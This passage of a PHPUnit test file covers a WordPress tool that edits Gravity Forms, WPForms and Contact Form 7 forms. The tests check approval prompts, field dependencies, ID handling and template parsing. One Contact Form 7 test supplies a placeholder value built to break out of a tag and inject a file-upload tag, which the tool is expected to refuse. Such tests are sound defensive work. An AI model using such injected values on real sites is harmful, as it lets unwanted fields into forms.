			$this->assertTrue( true, 'has none' );
			return;
		}
		$id    = $this->form( $plugin );
		$end   = array( 'action' => 'confirmation', 'confirmation' => $this->id_of( $plugin, 'end' ) );
		$right = array( $end + array( 'url' => 'https://example.com/thanks?k=right' ) );
		$this->approve( $this->update( $plugin, $id, $right ) );
		$this->assertOk( $this->update( $plugin, $id, $right ) );
		$asked = $this->update( $plugin, $id, $right );
		$this->assertAsks( $asked );
		$this->assertSame( $this->answer( $this->update( $plugin, $id, array( $end + array( 'url' => 'https://example.com/thanks?k=wrong' ) ) ) ), $this->answer( $asked ) );
	}

	public function test_guessed_labels_choices_and_titles_get_the_same_answer_right_or_wrong(): void {
		$over = $this->gravity();

		$over['title']                          = 'For owner@example.com';
		$over['fields'][0]['label']             = 'Ask owner@example.com';
		$over['fields'][2]['choices'][0]['text'] = 'owner@example.com';
		$id    = $this->form( 'gravity-forms', $over );
		$field = array( 'action' => 'change-field' );
		$cases = array(
			array( $field + array( 'field' => '1' ), 'label', 'Ask owner@example.com', 'Ask other@example.com' ),
			array( $field + array( 'field' => '3' ), 'choices', array( 'owner@example.com', 'Help' ), array( 'other@example.com', 'Help' ) ),
			array( array( 'action' => 'form' ), 'title', 'For owner@example.com', 'For other@example.com' ),
		);
		foreach ( $cases as list( $change, $key, $right, $wrong ) ) {
			$answer = $this->answer( $this->update( 'gravity-forms', $id, array( $change + array( $key => $right ) ) ) );
			$this->assertStringNotContainsString( 'no_change', $answer );
			$this->assertSame( $this->answer( $this->update( 'gravity-forms', $id, array( $change + array( $key => $wrong ) ) ) ), $answer, $key );
		}
		$this->assertSame( $this->answer( $this->create( 'gravity-forms', array( 'title' => 'For other@example.com' ) ) ), $this->answer( $this->create( 'gravity-forms', array( 'title' => 'For owner@example.com' ) ) ) );
	}

	/** @dataProvider plugins */
	public function test_an_approval_to_create_is_bound_to_the_admin_address( string $plugin ): void {
		$this->need( $plugin );
		$over  = array( 'notification' => array( 'to' => array( '{admin_email}', 'sales@example.com' ) ) );
		$asked = $this->create( $plugin, $over );
		$this->assertAsks( $asked );
		$this->assertOnlyTheCardShows( array( 'sales@example.com' ), $asked );
		$this->approve( $asked );
		update_option( 'admin_email', 'someone@example.com' );
		$this->assertAsks( $this->create( $plugin, $over ), 'what was approved went to another address' );
		$this->assertSame( 0, $this->count_rows( 'changes' ) );
	}

	public function test_gravity_checkboxes_keep_their_inputs_in_line_with_the_choices(): void {
		$made   = $this->assertOk( $this->create( 'gravity-forms', array( 'fields' => array( array( 'type' => 'checkboxes', 'label' => 'Pick', 'choices' => array( 'A', 'B' ) ) ) ) ) );
		$many   = array_map( 'strval', range( 101, 111 ) );
		$this->assertOk( $this->update( 'gravity-forms', $made['form_id'], array( array( 'action' => 'change-field', 'field' => '1', 'choices' => array_merge( array( 'B' ), $many ) ) ) ) );
		$field  = $this->whole( 'gravity-forms', $made['form_id'] )['display_meta']['fields'][0];
		$this->assertSame( array( '1.1', '1.2', '1.3', '1.4', '1.5', '1.6', '1.7', '1.8', '1.9', '1.11', '1.12', '1.13' ), array_column( $field['inputs'], 'id' ) );
		$this->assertSame( array_column( $field['choices'], 'text' ), array_column( $field['inputs'], 'label' ) );
	}

	public function test_gravity_choices_tied_to_answers_by_a_key_are_left_alone(): void {
		$over = $this->gravity();

		$over['fields'][2]['choices'][0]['key'] = 'k1';
		$id     = $this->form( 'gravity-forms', $over );
		$before = $this->whole( 'gravity-forms', $id );
		$this->assertRefused( 'not_supported', $this->update( 'gravity-forms', $id, array( array( 'action' => 'change-field', 'field' => '3', 'choices' => array( 'Help' ) ) ) ) );
		$this->assertSame( $before, $this->whole( 'gravity-forms', $id ) );
		$this->assertOk( $this->update( 'gravity-forms', $id, array( array( 'action' => 'change-field', 'field' => '3', 'label' => 'Group' ) ) ) );
	}

	public function test_wpforms_does_not_start_other_notifications_with_the_one_asked_for(): void {
		$id = $this->form( 'wpforms', array( 'settings' => array( 'notification_enable' => '0', 'notifications' => array( '2' => array( 'email' => 'b@example.com', 'subject' => 'x', 'message' => 'x' ) ) ) ) );
		$this->assertRefused( 'not_supported', $this->update( 'wpforms', $id, array( array( 'action' => 'notification', 'notification' => '1', 'active' => true ) ) ) );
	}

	public function test_wpforms_consent_text_follows_the_label(): void {
		$this->need( 'wpforms' );
		update_option( 'wpforms_settings', array( 'gdpr' => true ) );
		$made = $this->assertOk( $this->create( 'wpforms', array( 'fields' => array( array( 'type' => 'consent', 'label' => 'I agree', 'required' => true ) ) ) ) );
		$this->assertOk( $this->update( 'wpforms', $made['form_id'], array( array( 'action' => 'change-field', 'field' => '1', 'label' => 'I do agree' ) ) ) );
		$this->assertSame( 'I do agree', $this->whole( 'wpforms', $made['form_id'] )['data']['fields'][1]['choices'][1]['label'] );
	}

	public function test_gravity_never_reuses_the_id_of_a_removed_field_that_has_answers(): void {
		$id    = $this->form( 'gravity-forms' );
		$entry = \GFAPI::add_entry( array( 'form_id' => $id, '4' => 'An answer' ) );
		$gone  = array( array( 'action' => 'remove-field', 'field' => '4' ) );
		$this->approve( $this->update( 'gravity-forms', $id, $gone ) );
		$this->assertOk( $this->update( 'gravity-forms', $id, $gone ) );
		$this->assertSame( 'An answer', \GFAPI::get_entry( $entry )['4'] ?? gform_get_meta( $entry, '4' ), 'answers stay' );
		$added = $this->assertOk( $this->update( 'gravity-forms', $id, array( array( 'action' => 'add-field', 'type' => 'text', 'label' => 'New' ) ) ) );
		$this->assertSame( '5', $added['new_fields'][0]['id'] );
	}

	public function test_gravity_conditions_routing_and_feeds_keep_a_field(): void {
		$rule = array( 'actionType' => 'show', 'logicType' => 'all', 'rules' => array( array( 'fieldId' => '3', 'operator' => 'is', 'value' => 's1' ) ) );
		$over = $this->gravity();

		$over['fields'][3]['conditionalLogic']     = $rule;
		$over['notifications']['n1']['toType']     = 'routing';
		$over['notifications']['n1']['routing']    = array( array( 'fieldId' => '3', 'operator' => 'is', 'value' => 's1', 'email' => 'sales@example.com' ) );
		$id     = $this->form( 'gravity-forms', $over );
		$result = $this->update( 'gravity-forms', $id, array( array( 'action' => 'remove-field', 'field' => '3' ) ) );
		$this->assertRefused( 'field_in_use', $result );
		$this->assertStringContainsString( 'the field "Message"', $result->get_error_message() );
		$this->assertStringContainsString( 'the notification "Admin"', $result->get_error_message() );
		$this->assertAsks( $this->update( 'gravity-forms', $id, array( array( 'action' => 'change-field', 'field' => '3', 'choices' => array( 'Help' ) ) ) ), 'the choices decide who gets the email' );
		$this->assertRefused( 'not_supported', $this->update( 'gravity-forms', $id, array( array( 'action' => 'notification', 'notification' => 'n1', 'add_to' => array( 'a@example.com' ) ) ) ) );
	}

	public function test_gravity_refuses_a_title_that_is_taken(): void {
		$this->form( 'gravity-forms' );
		$this->assertRefused( 'bad_title', $this->create( 'gravity-forms', array( 'title' => 'Quote' ) ) );
		$this->assertRefused( 'bad_title', $this->create( 'gravity-forms', array( 'title' => '0012' ) ) );
	}

	public function test_wpforms_calculations_and_layouts_keep_a_field(): void {
		$id     = $this->form(
			'wpforms',
			array(
				'fields' => array(
					'4' => array( 'calculation_code' => '$F3 * 2' ),
					'5' => array( 'id' => '5', 'type' => 'layout', 'label' => 'Columns', 'columns-json' => '[{"width":"50","fields":[4]}]' ),
				),
			)
		);
		$result = $this->update( 'wpforms', $id, array( array( 'action' => 'remove-field', 'field' => '3' ) ) );
		$this->assertRefused( 'field_in_use', $result );
		$this->assertStringContainsString( 'the field "Message"', $result->get_error_message() );
		$result = $this->update( 'wpforms', $id, array( array( 'action' => 'remove-field', 'field' => '4' ) ) );
		$this->assertRefused( 'field_in_use', $result );
		$this->assertStringContainsString( 'the field "Columns"', $result->get_error_message() );
		$this->assertRefused( 'field_not_supported', $this->update( 'wpforms', $id, array( array( 'action' => 'change-field', 'field' => '5', 'label' => 'x' ) ) ) );
	}

	public function test_contact_form_7_leaves_unclear_markup_and_escaped_tags_alone(): void {
		$template = "Name [text a] and [email b]\n[[text c]] <label>Two [text d] [text e]</label>\n[acceptance ok] I agree [/acceptance]\r\n[submit \"Go\"]";
		$id       = $this->form( 'contact-form-7', array( 'form' => $template ) + $this->cf7() );
		$stored   = $this->whole( 'contact-form-7', $id )['_form'];
		$this->assertRefused( 'unclear_template', $this->update( 'contact-form-7', $id, array( array( 'action' => 'change-field', 'field' => 'a', 'label' => 'x' ) ) ) );
		$this->assertRefused( 'unclear_template', $this->update( 'contact-form-7', $id, array( array( 'action' => 'remove-field', 'field' => 'd' ) ) ) );
		$this->assertOk( $this->update( 'contact-form-7', $id, array( array( 'action' => 'change-field', 'field' => 'ok', 'label' => 'Yes', 'required' => false ), array( 'action' => 'change-field', 'field' => 'a', 'required' => true ) ) ) );
		$this->assertSame( str_replace( array( '[acceptance ok] I agree ', '[text a]' ), array( '[acceptance ok optional] Yes ', '[text* a]' ), $stored ), $this->whole( 'contact-form-7', $id )['_form'] );
		$odd = $this->form( 'contact-form-7', array( 'form' => '[text a "x[y"] <label>B [text b]</label>' ) + $this->cf7() );
		$this->assertRefused( 'unclear_template', $this->update( 'contact-form-7', $odd, array( array( 'action' => 'change-field', 'field' => 'b', 'label' => 'x' ) ) ), 'Contact Form 7 sees a tag here that this tool does not' );
		foreach ( array(
			'a] [file x'   => 'tag_not_allowed',
			'both " and \'' => 'bad_text',
			'a|b'          => 'bad_text',
		) as $text => $code ) {
			$this->assertRefused( $code, $this->update( 'contact-form-7', $id, array( array( 'action' => 'change-field', 'field' => 'a', 'placeholder' => $text ) ) ), $text );
		}
	}

	public function test_contact_form_7_keeps_the_other_headers_with_a_new_reply_address(): void {
		$id     = $this->form( 'contact-form-7' );
		$change = array( array( 'action' => 'notification', 'notification' => 'mail', 'reply_to' => 'sales@example.com' ) );
		$this->approve( $this->update( 'contact-form-7', $id, $change ) );
		$this->assertOk( $this->update( 'contact-form-7', $id, $change ) );
		$mail = $this->whole( 'contact-form-7', $id )['_mail'];
		$this->assertSame( "X-Own: yes\nReply-To: sales@example.com\nBcc: books@example.com", $mail['additional_headers'] );
		$this->assertSame( 'uploads/terms.pdf', $mail['attachments'] );
	}
}
